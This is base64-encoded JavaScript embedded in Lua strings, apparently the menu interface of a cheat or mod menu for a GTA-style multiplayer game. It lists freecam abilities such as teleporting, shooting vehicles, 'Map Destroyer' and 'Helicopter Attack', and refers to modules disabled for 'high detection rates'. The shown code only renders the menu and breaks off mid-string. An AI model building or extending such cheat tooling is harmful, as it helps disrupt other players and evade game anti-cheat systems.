VkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkAogICBDT05TVEFOVFMg4oCUIG1pcnJvciB0aGUgTHVhIGZyZWVjYW0gdGFibGVzCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpjb25zdCBGUkVFQ0FNID0gewogIG9wdGlvbnM6IFsiRGVmYXVsdCIsIlRlbGVwb3J0IiwiU2hvb3QgV2VhcG9uIiwiU2hvb3QgVmVoaWNsZSIsIk1hcCBEZXN0cm95ZXIiLCJTcGF3biBPYmplY3QiLCJIZWxpY29wdGVyIEF0dGFjayJdLAogIHdlYXBvbnM6IFsiV0VBUE9OX0FQUElTVE9MIiwiV0VBUE9OX1BJU1RPTCIsIldFQVBPTl9TTUciLCJXRUFQT05fQVNTQVVMVFJJRkxFIiwiV0VBUE9OX1JQRyIsIldFQVBPTl9QRVJNS0lMTCIsIldFQVBPTl9BSVJTVFJJS0VfUk9DS0VUIl0sCiAgdmVoaWNsZXM6IFsiQWRkZXIiLCJaZW50b3JubyIsIkNvbWV0IiwiQmFuc2hlZSIsIlRyYXNoIiwiRHVtcCJdLAogIG1hcHM6IFsiQ2l0eSIsIkRvY2tzIiwiUGxheWEgVmlzdGEiLCJNb3VudGFpbiIsIlBpbmsgQ2FnZSIsIlZlc3B1Y2NpIiwiTWVnYSBNYWxsIiwiUGxhdGZvcm0iLCJCaWcgUmluZyIsIlR1YmUiLCJE" ..
    "ZXNzZXJ0IiwiR29hbCIsIkJpZyBTdGF0dWUgMiIsIkhvdXNlIl0sCiAgb2JqZWN0czogWyJCaWcgVGlyZXMiLCJEb21lIiwgIkJsYWNrIFN1cmZhY2UiLCJTcGlubmluZyBPYmplY3QiXQp9OwoKY29uc3QgSUNPTlMgPSB7CiAgInBoLXBlcnNvbiI6ICJNMTIgMTJhNCA0IDAgMSAwIDAtOCA0IDQgMCAwIDAgMCA4em0tOCA4YTggOCAwIDAgMSAxNiAweiIsCiAgInBoLXVzZXIiOiAgICJNMTIgMTJhNCA0IDAgMSAwIDAtOCA0IDQgMCAwIDAgMCA4em0tOCA4YTggOCAwIDAgMSAxNiAweiIsCiAgInBoLWdsb2JlIjogICJNMTIgMmExMCAxMCAwIDEgMCAwIDIwIDEwIDEwIDAgMCAwIDAtMjB6bTAgMS42YTguNCA4LjQgMCAwIDEgNi45IDMuNkg1LjFBOC40IDguNCAwIDAgMSAxMiAzLjZ6TTMuNiAxMmMwLTEgLjItMS45LjUtMi44aDE1LjhjLjMuOS41IDEuOS41IDIuOHMtLjIgMS45LS41IDIuOEg0LjFjLS4zLS45LS41LTEuOS0uNS0yLjh6bTIuNCA2LjlBOC40IDguNCAwIDAgMSA1LjEgMTdoMTMuOGE4LjQgOC40IDAgMCAxLTEgMS45eiIsCiAgInBoLWNhciI6ICAgICJNNCAxM2wxLjgtNC40QTMgMyAwIDAgMSA4LjYgN2g2LjhhMyAzIDAgMCAxIDIuOCAxLjZMMjAgMTN2NWExIDEgMCAwIDEtMSAxaC0xYTEgMSAwIDAgMS0xLTF2LTFIN3YxYTEgMSAwIDAgMS0xIDFINWExIDEgMCAwIDEtMS0xem0yLjItMWgxMS42bC0xLjItMi45YTEgMSAwIDAgMC0uOS0uNkg4LjNhMSAxIDAgMCAwLS45LjZ6TTcuNSAxMi41YTEuMiAxLjIgMCAxIDAgMCAyLjQgMS4yIDEuMiAwIDAgMCAwLTIuNHptOSAwYTEuMiAxLjIgMCAxIDAgMCAyLjQgMS4yIDEuMiAwIDAgMCAwLTIuNHoiLAogICJwaC1tYXAtcGluIjoiTTEyIDJhNyA3IDAgMCAwLTcgN2MwIDQuNCA0LjYgOS4xIDYuMyAxMC43YTEgMSAwIDAgMCAxLjQgMEMxNC40IDE4LjEgMTkgMTMuNCAxOSA5YTcgNyAwIDAgMC03LTd6bTAgOS41QTIuNSAyLjUgMCAxIDEgMTIgNi41YTIuNSAyLjUgMCAwIDEgMCA1eiIsCiAgInBoLWRpYW1vbmQiOiJNMTIgMiAyIDEybDEwIDEwIDEwLTEweiIKfTsKY29uc3QgaWNvblN2ZyA9IChjbHMpID0+IHsKICBjb25zdCBwID0gSUNPTlNbU3RyaW5nKGNscyB8fCAiIikudHJpbSgpXSB8fCBJQ09OU1sicGgtZGlhbW9uZCJdOwogIHJldHVybiBgPHN2ZyB2aWV3Qm94PSIwIDAgMjQgMjQiPjxwYXRoIGQ9IiR7cH0iLz48L3N2Zz5gOwp9OwoKLyog4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQCiAgIFNUQVRFCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpjb25zdCBTID0gewogIHZpc2libGU6IGZhbHNlLAogIGVsZW1lbnRzOiBbXSwKICBpbmRleDogMCwKICBwYXRoOiBbXSwKICBjYXRlZ29yaWVzOiBudWxsLAogIGNhdGVnb3J5SW5kZXg6IDAsCiAgZnJlZWNhbTogeyB2aXNpYmxlOiBmYWxzZSwgaG92ZXI6IDAsIHdlYXBvbjogMSwgdmVoaWNsZTogMSwgbWFwOiAxLCBvYmplY3Q6IDEgfSwKICBrYjogeyB2aXNpYmxlOiBmYWxzZSwgdGl0bGU6ICIiLCB2YWx1ZTogIiIgfSwKICBzaWc6ICIiLAogIGxhc3RJbmRleDogLTEKfTsKCmNvbnN0ICQgPSAoaWQpID0+IGRvY3VtZW50LmdldEVsZW1lbnRCeUlkKGlkKTsKY29uc3QgZWxzID0gewogIG1lbnU6ICQoIm1lbnUiKSwgbGlzdDogJCgibGlzdCIpLCBjcnVtYnM6ICQoImNydW1icyIpLCB0YWJzOiAkKCJ0YWJzIiksCiAgZGVzY1RhZzogJCgiZGVzY1RhZyIpLCBkZXNjVHh0OiAkKCJkZXNjVHh0IiksCiAgdW5hbWU6ICQoInVuYW1lIiksIHVFeHA6ICQoInVFeHAiKSwKICBmcmVlY2FtOiAkKCJmcmVlY2FtIiksIGZjT3B0czogJCgiZnJlZWNhbU9wdHMiKSwKICBrYjogJCgia2V5Ym9hcmQiKSwga2JUaXRsZTogJCgia2JUaXRsZSIpLCBrYlZhbHVlOiAkKCJrYlZhbHVlIiksIHNjcmltOiAkKCJzY3JpbSIpLAogIHRvYXN0czog" ..
    "JCgidG9hc3RzIikKfTsKCmNvbnN0IGVzYyA9ICh2KSA9PiBTdHJpbmcodiA/PyAiIikucmVwbGFjZSgvWyY8PiInXS9nLCAoYykgPT4gKHsgIiYiOiAiJmFtcDsiLCAiPCI6ICImbHQ7IiwgIj4iOiAiJmd0OyIsICJcIiI6ICImcXVvdDsiLCAiJyI6ICImIzM5OyIgfVtjXSkpOwoKLyog4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQCiAgIEhFTFBFUlMKICAg4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQ4pWQICovCmNvbnN0IHZhbHVlVGV4dCA9IChlKSA9PiB7CiAgaWYgKCFBcnJheS5pc0FycmF5KGUudmFsdWVzKSB8fCAhZS52YWx1ZXMubGVuZ3RoKSByZXR1cm4gIuKAlCI7CiAgY29uc3QgaSA9IE1hdGgubWluKE1hdGgubWF4KE51bWJlcihlLnZhbHVlKSB8fCAxLCAxKSwgZS52YWx1ZXMubGVuZ3RoKSAtIDE7CiAgcmV0dXJuIGUudmFsdWVzW2ldID8/ICLigJQiOwp9Owpjb25zdCBzbGlkZXJQY3QgPSAoZSkgPT4gewogIGNvbnN0IG1pbiA9IE51bWJlcihlLm1pbiA/PyAwKSwgbWF4ID0gTnVtYmVyKGUubWF4ID8/IDEwMCksIHYgPSBOdW1iZXIoZS52YWx1ZSA/PyBtaW4pOwogIHJldHVybiBtYXggPiBtaW4gPyBNYXRoLm1pbigxMDAsIE1hdGgubWF4KDAsICgodiAtIG1pbikgLyAobWF4IC0gbWluKSkgKiAxMDApKSA6IDA7Cn07CmNvbnN0IHNsaWRlclRleHQgPSAoZSkgPT4gewogIGNvbnN0IHN0ZXAgPSBOdW1iZXIoZS5zdGVwID8/IDEpOwogIGNvbnN0IGQgPSBTdHJpbmcoc3RlcCkuaW5jbHVkZXMoIi4iKSA/IFN0cmluZyhzdGVwKS5zcGxpdCgiLiIpWzFdLmxlbmd0aCA6IDA7CiAgcmV0dXJuIE51bWJlcihlLnZhbHVlID8/IGUubWluID8/IDApLnRvRml4ZWQoZCk7Cn07CgovKiBzdHJ1Y3R1cmUgc2lnbmF0dXJlOiByZWJ1aWxkIG9ubHkgd2hlbiB0aGUgbGlzdCBhY3R1YWxseSBjaGFuZ2VzIHNoYXBlICovCmNvbnN0IHNpZ25hdHVyZSA9IChsaXN0KSA9PiBsaXN0Lm1hcCgoZSkgPT4KICBbZS50eXBlLCBlLmxhYmVsLCBlLnZhbHVlcyA/IGUudmFsdWVzLmxlbmd0aCA6IDAsIGUubG9ja2VkID8gMSA6IDAsIGUubWluLCBlLm1heCwgZS5zdGVwXS5qb2luKCJ+IikKKS5qb2luKCJcdTAwMDEiKTsKCi8qIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkAogICBST1cgUkVOREVSSU5HCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpmdW5jdGlvbiByb3dIdG1sKGUsIGkpIHsKICBpZiAoZS50eXBlID09PSAiZGl2aWRlciIpCiAgICByZXR1cm4gYDxsaSBjbGFzcz0iZGl2aWRlciIgZGF0YS1pPSIke2l9Ij4ke2UubGFiZWwgPyBgPHNwYW4+JHtlc2MoZS5sYWJlbCl9PC9zcGFuPmAgOiAiPHNwYW4+PC9zcGFuPiJ9PC9saT5gOwoKICBjb25zdCBzZWwgPSBpID09PSBTLmluZGV4ID8gIiBzZWwiIDogIiI7CiAgY29uc3QgbG9ja2VkID0gZS5sb2NrZWQgPyAiIGxvY2tlZCIgOiAiIjsKICBjb25zdCBpY29uID0gYDxzcGFuIGNsYXNzPSJpYyI+JHtpY29uU3ZnKGUuaWNvbil9PC9zcGFuPmA7CiAgY29uc3QgbGFiZWwgPSBgPHNwYW4gY2xhc3M9ImxiIj4ke2VzYyhlLmxhYmVsIHx8ICJVbnRpdGxlZCIpfTwvc3Bhbj5gOwogIGxldCBy" ..
    "aWdodCA9ICIiOwoKICBzd2l0Y2ggKGUudHlwZSkgewogICAgY2FzZSAic3ViTWVudSI6CiAgICAgIHJpZ2h0ID0gYDxzcGFuIGNsYXNzPSJ2YWwiPjxzcGFuIGNsYXNzPSJ0Ij5vcGVuPC9zcGFuPjxzcGFuIGNsYXNzPSJhcnciPuKAujwvc3Bhbj48L3NwYW4+YDsKICAgICAgYnJlYWs7CiAgICBjYXNlICJidXR0b24iOgogICAgICByaWdodCA9IGA8c3BhbiBjbGFzcz0icnVuIj48c3ZnIHZpZXdCb3g9IjAgMCAyNCAyNCI+PHBhdGggZD0iTTggNXYxNGwxMS03eiIvPjwvc3ZnPnJ1bjwvc3Bhbj5gOwogICAgICBicmVhazsKICAgIGNhc2UgImNoZWNrYm94IjoKICAgICAgcmlnaHQgPSBgPHNwYW4gY2xhc3M9InN3JHtlLmNoZWNrZWQgPyAiIG9uIiA6ICIifSI+PC9zcGFuPmA7CiAgICAgIGJyZWFrOwogICAgY2FzZSAic2Nyb2xsYWJsZSI6CiAgICBjYXNlICJzY3JvbGxhYmxlLWNoZWNrYm94IjoKICAgICAgcmlnaHQgPSBgPHNwYW4gY2xhc3M9InZhbCI+PHNwYW4gY2xhc3M9ImFydyI+4oC5PC9zcGFuPjxzcGFuIGNsYXNzPSJ0IiBkYXRhLXY9IiR7aX0iPiR7ZXNjKHZhbHVlVGV4dChlKSl9PC9zcGFuPjxzcGFuIGNsYXNzPSJhcnciPuKAujwvc3Bhbj48L3NwYW4+YAogICAgICAgICsgKGUudHlwZSA9PT0gInNjcm9sbGFibGUtY2hlY2tib3giID8gYDxzcGFuIGNsYXNzPSJzdyR7ZS5jaGVja2VkID8gIiBvbiIgOiAiIn0iIGRhdGEtcz0iJHtpfSI+PC9zcGFuPmAgOiAiIik7CiAgICAgIGJyZWFrOwogICAgY2FzZSAic2xpZGVyIjoKICAgIGNhc2UgInNsaWRlci1jaGVja2JveCI6CiAgICAgIHJpZ2h0ID0gYDxzcGFuIGNsYXNzPSJzbCI+CiAgICAgICAgICA8c3BhbiBjbGFzcz0idHJhY2siPjxzcGFuIGNsYXNzPSJmaWxsIiBkYXRhLWY9IiR7aX0iIHN0eWxlPSJ3aWR0aDoke3NsaWRlclBjdChlKX0lIj48L3NwYW4+PHNwYW4gY2xhc3M9Imtub2IiIGRhdGEtaz0iJHtpfSIgc3R5bGU9ImxlZnQ6JHtzbGlkZXJQY3QoZSl9JSI+PC9zcGFuPjwvc3Bhbj4KICAgICAgICAgIDxzcGFuIGNsYXNzPSJudW0iIGRhdGEtbj0iJHtpfSI+JHtzbGlkZXJUZXh0KGUpfTwvc3Bhbj4KICAgICAgICA8L3NwYW4+YAogICAgICAgICsgKGUudHlwZSA9PT0gInNsaWRlci1jaGVja2JveCIgPyBgPHNwYW4gY2xhc3M9InN3JHtlLmNoZWNrZWQgPyAiIG9uIiA6ICIifSIgZGF0YS1zPSIke2l9Ij48L3NwYW4+YCA6ICIiKTsKICAgICAgYnJlYWs7CiAgICBkZWZhdWx0OgogICAgICByaWdodCA9IGA8c3BhbiBjbGFzcz0idmFsIj48c3BhbiBjbGFzcz0idCI+JHtlc2MoZS50eXBlIHx8ICIiKX08L3NwYW4+PC9zcGFuPmA7CiAgfQoKICByZXR1cm4gYDxsaSBjbGFzcz0icm93JHtzZWx9JHtsb2NrZWR9IiBkYXRhLWk9IiR7aX0iPiR7aWNvbn0ke2xhYmVsfTxzcGFuIGNsYXNzPSJydCI+JHtyaWdodH08L3NwYW4+PC9saT5gOwp9CgovKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAKICAgUEFUQ0gg4oCUIG5vIERPTSByZWJ1aWxkLCBzbyBzY3JvbGwgKyB0cmFuc2l0aW9ucyBzdXJ2aXZlCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpmdW5jdGlvbiBwYXRjaCgpIHsKICBjb25zdCBsaXN0ID0gUy5lbGVtZW50czsKCiAgLyogc2VsZWN0aW9uICovCiAgaWYgKFMubGFzdEluZGV4ICE9PSBTLmluZGV4KSB7CiAgICBjb25zdCBwcmV2ID0gZWxzLmxpc3QucXVlcnlTZWxlY3RvcihgLnJvdy5zZWxgKTsKICAgIGlmIChwcmV2KSBwcmV2LmNsYXNzTGlzdC5yZW1vdmUoInNlbCIpOwogICAgY29uc3QgbmV4dCA9IGVscy5saXN0LnF1ZXJ5U2VsZWN0b3IoYC5yb3dbZGF0YS1pPSIke1MuaW5kZXh9Il1gKTsKICAgIGlmIChuZXh0KSBuZXh0LmNsYXNzTGlzdC5hZGQoInNlbCIpOwogICAgaWYgKG5leHQgJiYgUy5sYXN0SW5kZXggPj0gMCkgc2Nyb2xsSW50b1ZpZXco" ..
    "bmV4dCk7CiAgICBTLmxhc3RJbmRleCA9IFMuaW5kZXg7CiAgfQoKICAvKiB2YWx1ZXMgKi8KICBsaXN0LmZvckVhY2goKGUsIGkpID0+IHsKICAgIGlmICghZSB8fCBlLnR5cGUgPT09ICJkaXZpZGVyIikgcmV0dXJuOwogICAgaWYgKGUudHlwZSA9PT0gImNoZWNrYm94IiB8fCBlLnR5cGUgPT09ICJzY3JvbGxhYmxlLWNoZWNrYm94IiB8fCBlLnR5cGUgPT09ICJzbGlkZXItY2hlY2tib3giKSB7CiAgICAgIGNvbnN0IHN3ID0gZWxzLmxpc3QucXVlcnlTZWxlY3RvcihgLnN3W2RhdGEtcz0iJHtpfSJdYCkgfHwKICAgICAgICAoZS50eXBlID09PSAiY2hlY2tib3giID8gZWxzLmxpc3QucXVlcnlTZWxlY3RvcihgLnJvd1tkYXRhLWk9IiR7aX0iXSAuc3dgKSA6IG51bGwpOwogICAgICBpZiAoc3cpIHN3LmNsYXNzTGlzdC50b2dnbGUoIm9uIiwgISFlLmNoZWNrZWQpOwogICAgfQogICAgaWYgKGUudHlwZSA9PT0gInNjcm9sbGFibGUiIHx8IGUudHlwZSA9PT0gInNjcm9sbGFibGUtY2hlY2tib3giKSB7CiAgICAgIGNvbnN0IHQgPSBlbHMubGlzdC5xdWVyeVNlbGVjdG9yKGAudFtkYXRhLXY9IiR7aX0iXWApOwogICAgICBpZiAodCAmJiB0LnRleHRDb250ZW50ICE9PSB2YWx1ZVRleHQoZSkpIHQudGV4dENvbnRlbnQgPSB2YWx1ZVRleHQoZSk7CiAgICB9CiAgICBpZiAoZS50eXBlID09PSAic2xpZGVyIiB8fCBlLnR5cGUgPT09ICJzbGlkZXItY2hlY2tib3giKSB7CiAgICAgIGNvbnN0IHBjdCA9IHNsaWRlclBjdChlKSArICIlIjsKICAgICAgY29uc3QgZiA9IGVscy5saXN0LnF1ZXJ5U2VsZWN0b3IoYC5maWxsW2RhdGEtZj0iJHtpfSJdYCk7CiAgICAgIGNvbnN0IGsgPSBlbHMubGlzdC5xdWVyeVNlbGVjdG9yKGAua25vYltkYXRhLWs9IiR7aX0iXWApOwogICAgICBjb25zdCBuID0gZWxzLmxpc3QucXVlcnlTZWxlY3RvcihgLm51bVtkYXRhLW49IiR7aX0iXWApOwogICAgICBpZiAoZikgZi5zdHlsZS53aWR0aCA9IHBjdDsKICAgICAgaWYgKGspIGsuc3R5bGUubGVmdCA9IHBjdDsKICAgICAgaWYgKG4gJiYgbi50ZXh0Q29udGVudCAhPT0gc2xpZGVyVGV4dChlKSkgbi50ZXh0Q29udGVudCA9IHNsaWRlclRleHQoZSk7CiAgICB9CiAgfSk7CgogIHJlbmRlckRlc2MoKTsKfQoKZnVuY3Rpb24gcmVuZGVyU3RydWN0dXJlKCkgewogIGNvbnN0IGxpc3QgPSBTLmVsZW1lbnRzOwogIGVscy5saXN0LmlubmVySFRNTCA9IGxpc3QubGVuZ3RoCiAgICA/IGxpc3QubWFwKHJvd0h0bWwpLmpvaW4oIiIpCiAgICA6IGA8bGkgY2xhc3M9ImVtcHR5Ij5ObyBvcHRpb25zIGluIHRoaXMgY2F0ZWdvcnkuPC9saT5gOwogIFMubGFzdEluZGV4ID0gLTE7CiAgcGF0Y2goKTsKICBjb25zdCBub2RlID0gZWxzLmxpc3QucXVlcnlTZWxlY3RvcihgLnJvd1tkYXRhLWk9IiR7Uy5pbmRleH0iXWApOwogIGlmIChub2RlKSBzY3JvbGxJbnRvVmlldyhub2RlKTsKfQoKZnVuY3Rpb24gc2Nyb2xsSW50b1ZpZXcobm9kZSkgewogIGNvbnN0IGxyID0gZWxzLmxpc3QuZ2V0Qm91bmRpbmdDbGllbnRSZWN0KCk7CiAgY29uc3QgbnIgPSBub2RlLmdldEJvdW5kaW5nQ2xpZW50UmVjdCgpOwogIGlmIChuci50b3AgPCBsci50b3AgKyAyKSBlbHMubGlzdC5zY3JvbGxUb3AgLT0gbHIudG9wICsgMiAtIG5yLnRvcDsKICBlbHNlIGlmIChuci5ib3R0b20gPiBsci5ib3R0b20gLSAyKSBlbHMubGlzdC5zY3JvbGxUb3AgKz0gbnIuYm90dG9tIC0gKGxyLmJvdHRvbSAtIDIpOwp9CgovKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAKICAgQ0hST01FIOKAlCBjcnVtYnMsIGNhdGVnb3JpZXMsIGRlc2NyaXB0aW9uCiAgIOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkOKVkCAqLwpmdW5jdGlvbiByZW5kZXJDcnVtYnMoKSB7CiAgY29uc3QgcCA9IEFycmF5LmlzQXJyYXkoUy5wYXRoKSA/IFMu" ..
    "cGF0aC5maWx0ZXIoQm9vbGVhbikgOiBbXTsKICBpZiAoIXAubGVuZ3RoKSB7IGVscy5jcnVtYnMuaW5uZXJIVE1MID0gIiI7IHJldHVybjsgfQogIGNvbnN0IHBhcnRzID0gW2A8c3Bhbj5yb290PC9zcGFuPmBdOwogIHAuZm9yRWFjaCgoc2VnLCBpKSA9PiB7CiAgICBwYXJ0cy5wdXNoKGA8c3BhbiBjbGFzcz0ic2VwIj7igLo8L3NwYW4+YCk7CiAgICBwYXJ0cy5wdXNoKGA8c3BhbiR7aSA9PT0gcC5sZW5ndGggLSAxID8gJyBjbGFzcz0iaGVyZSInIDogIiJ9PiR7ZXNjKHNlZyl9PC9zcGFuPmApOwogIH0pOwogIGNvbnN0IG4gPSBTLmVsZW1lbnRzLmxlbmd0aDsKICBwYXJ0cy5wdXNoKGA8c3BhbiBjbGFzcz0iY291bnQiPiR7bn0gJHtuID09PSAxID8gImVudHJ5IiA6ICJlbnRyaWVzIn08L3NwYW4+YCk7CiAgZWxzLmNydW1icy5pbm5lckhUTUwgPSBwYXJ0cy5qb2luKCIiKTsKfQoKZnVuY3Rpb24gcmVuZGVyVGFicygpIHsKICBjb25zdCBjYXRzID0gQXJyYXkuaXNBcnJheShTLmNhdGVnb3JpZXMpID8gUy5jYXRlZ29yaWVzIDogbnVsbDsKICBpZiAoIWNhdHMgfHwgIWNhdHMubGVuZ3RoKSB7IGVscy50YWJzLmlubmVySFRNTCA9ICIiOyByZXR1cm47IH0KICBlbHMudGFicy5pbm5lckhUTUwgPSBjYXRzLm1hcCgoYywgaSkgPT4gewogICAgY29uc3Qgb24gPSBpID09PSBTLmNhdGVnb3J5SW5kZXggPyAiIG9uIiA6ICIiOwogICAgcmV0dXJuIGA8c3BhbiBjbGFzcz0iY2hpcCR7b259Ij48c3BhbiBjbGFzcz0iayI+JHtpICsgMX08L3NwYW4+JHtlc2MoYy5sYWJlbCB8fCAidGFiIil9PC9zcGFuPmA7CiAgfSkuam9pbigiIik7Cn0KCmNvbnN0IERFU0NfVEFHUyA9IHsKICBzdWJNZW51OiAiT1BFTiIsIGJ1dHRvbjogIkFDVElPTiIsIGNoZWNrYm94OiAiVE9HR0xFIiwKICBzY3JvbGxhYmxlOiAiQ1lDTEUiLCAic2Nyb2xsYWJsZS1jaGVja2JveCI6ICJDWUNMRSIsCiAgc2xpZGVyOiAiQURKVVNUIiwgInNsaWRlci1jaGVja2JveCI6ICJBREpVU1QiCn07CgpmdW5jdGlvbiByZW5kZXJEZXNjKCkgewogIGNvbnN0IGUgPSBTLmVsZW1lbnRzW1MuaW5kZXhdOwogIGlmICghZSB8fCBlLnR5cGUgPT09ICJkaXZpZGVyIikgewogICAgZWxzLmRlc2NUYWcudGV4dENvbnRlbnQgPSAiSU5GTyI7CiAgICBlbHMuZGVzY1R4dC50ZXh0Q29udGVudCA9ICJTZWxlY3QgYW4gb3B0aW9uLiI7CiAgICByZXR1cm47CiAgfQogIGVscy5kZXNjVGFnLnRleHRDb250ZW50ID0gREVTQ19UQUdTW2UudHlwZV0gfHwgIklORk8iOwogIGVscy5kZXNjVHh0LnRleHRDb250ZW50ID0gZS5kZXNjIHx8IChlLmxvY2tlZAogICAgPyAiVGhpcyBtb2R1bGUgaGFzIGJlZW4gZGlzYWJsZWQgZHVlIHRvIGhpZ2ggZGV0ZWN0aW9uIHJhdGVzLiIKICAgIDogIk5vIGRlc2NyaXB0aW9uLiIpOwp9CgovKiDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAKICAgRlJFRUNBTQogICDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZDilZAgKi8KZnVuY3Rpb24gcmVuZGVyRnJlZWNhbSgpIHsKICBjb25zdCBmID0gUy5mcmVlY2FtOwogIGNvbnN0IHBpY2sgPSAoYXJyLCBpZHgpID0+IGFycltNYXRoLm1pbihNYXRoLm1heChOdW1iZXIoaWR4KSB8fCAxLCAxKSwgYXJyLmxlbmd0aCkgLSAxXSA/PyAi4oCUIjsKICBjb